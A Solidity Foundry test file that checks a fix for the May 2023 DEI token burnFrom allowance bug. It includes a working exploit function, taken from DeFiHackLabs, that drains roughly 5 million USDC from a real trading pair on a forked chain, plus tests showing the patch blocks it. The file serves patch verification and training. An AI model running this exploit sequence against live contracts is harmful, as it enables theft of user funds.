// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the DEI (May 2023) burnFrom allowance bug.
//
// The fix (patch/fix.diff): burnFrom reads _allowances[account][msg.sender]
// instead of _allowances[msg.sender][account]. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// implementation's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. The runtime is etched over the implementation the proxy
// delegatecalls, 0xbc1b62db…ec55.
//
// Run: _shared/run_poc.sh 2023-05-DEI_exp --match-path test/DEI_patch.sol -vv

interface IDEIPatch {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function burnFrom(address account, uint256 amount) external;
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IUSDCPatch {
    function balanceOf(address account) external view returns (uint256);
}

interface IStablePairPatch {
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract DEIPatchTest is Test {
    IDEIPatch constant DEI = IDEIPatch(0xDE1E704dae0B4051e80DAbB26ab6ad6c12262DA0);
    IUSDCPatch constant USDC = IUSDCPatch(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    IStablePairPatch constant PAIR = IStablePairPatch(0x7DC406b9B904a52D10E19E848521BbA2dE74888b);
    address constant IMPL = 0xBC1b62dB243B51dabCd9540473324f36E094EC55;

    uint256 constant STOLEN_USDC = 5_047_470_472_572;
    string constant PATCHED_RUNTIME = "patch/runtime/0xbc1b62db243b51dabcd9540473324f36e094ec55.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 87_626_024);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(IMPL, code);
    }

    /// The DeFiHackLabs attack from test/DEI_exp.sol. address(this) is the attacker.
    function attack() public {
        DEI.approve(address(PAIR), type(uint256).max);
        DEI.burnFrom(address(PAIR), 0);
        DEI.transferFrom(address(PAIR), address(this), DEI.balanceOf(address(PAIR)) - 1);
        PAIR.sync();
        DEI.transfer(address(PAIR), DEI.balanceOf(address(this)));
        PAIR.swap(0, STOLEN_USDC, address(this), "");
    }

    /// Control: the unpatched implementation grants the attacker the pair's DEI and the swap pays out the USDC.
    function test_vulnerable_exploitDrainsUsdc() public {
        assertEq(USDC.balanceOf(address(this)), 0, "attacker starts with no USDC");
        uint256 pairUsdcBefore = USDC.balanceOf(address(PAIR));
        attack();
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: pair USDC left", USDC.balanceOf(address(PAIR)), 6);
        assertEq(USDC.balanceOf(address(this)), STOLEN_USDC, "vulnerable run drains the USDC");
        assertEq(USDC.balanceOf(address(PAIR)), pairUsdcBefore - STOLEN_USDC, "pair paid the stolen USDC");
    }

    /// The patched implementation: the same attack reverts and both reserves stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdcBefore = USDC.balanceOf(address(PAIR));
        uint256 pairDeiBefore = DEI.balanceOf(address(PAIR));
        uint256 attackerUsdcBefore = USDC.balanceOf(address(this));
        vm.expectRevert(bytes("LERC20: transfer amount exceeds allowance"));
        this.attack();
        emit log_named_decimal_uint("patched: pair DEI", DEI.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair USDC", USDC.balanceOf(address(PAIR)), 6);
        assertEq(USDC.balanceOf(address(this)), attackerUsdcBefore, "attacker gained no USDC");
        assertEq(USDC.balanceOf(address(PAIR)), pairUsdcBefore, "pair USDC unchanged");
        assertEq(DEI.balanceOf(address(PAIR)), pairDeiBefore, "pair DEI unchanged");
        assertEq(DEI.allowance(address(PAIR), address(this)), 0, "no allowance was granted");
    }

    /// Honest burnFrom spends a real allowance and burns that many tokens. A zero burn grants nothing.
    function test_patched_burnFromSpendsAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 supplyBefore = DEI.totalSupply();
        deal(address(DEI), alice, 10 ether, true);
        assertEq(DEI.balanceOf(alice), 10 ether, "alice funded");
        assertEq(DEI.totalSupply(), supplyBefore + 10 ether, "supply increased with the deal");

        vm.prank(alice);
        DEI.approve(bob, 4 ether);
        assertEq(DEI.allowance(alice, bob), 4 ether, "alice approved bob");

        vm.prank(bob);
        DEI.burnFrom(alice, 3 ether);
        assertEq(DEI.balanceOf(alice), 7 ether, "3 DEI burned");
        assertEq(DEI.balanceOf(bob), 0, "burn does not credit the caller");
        assertEq(DEI.allowance(alice, bob), 1 ether, "allowance decreased by the burn");
        assertEq(DEI.totalSupply(), supplyBefore + 7 ether, "supply decreased by the burn");

        uint256 bal = DEI.balanceOf(alice);
        vm.prank(bob);
        vm.expectRevert();
        DEI.burnFrom(alice, 2 ether); // only 1 DEI of allowance left
        assertEq(DEI.balanceOf(alice), bal, "failed burnFrom moves nothing");
        assertEq(DEI.allowance(alice, bob), 1 ether, "failed burnFrom leaves the allowance");

        // The attack's shape: approve a victim, then burnFrom(victim, 0). Must not grant allowance.
        address eve = makeAddr("eve");
        uint256 pairDei = DEI.balanceOf(address(PAIR));
        vm.startPrank(eve);
        DEI.approve(address(PAIR), type(uint256).max);
        DEI.burnFrom(address(PAIR), 0);
        vm.stopPrank();
        assertEq(DEI.allowance(address(PAIR), eve), 0, "burnFrom(pair, 0) grants nothing");
        assertEq(DEI.balanceOf(address(PAIR)), pairDei, "zero burn leaves the pair's DEI");
        emit log_string("patched: burnFrom spent 3 DEI of a 4 DEI allowance; burnFrom(pair, 0) granted 0");
    }
}
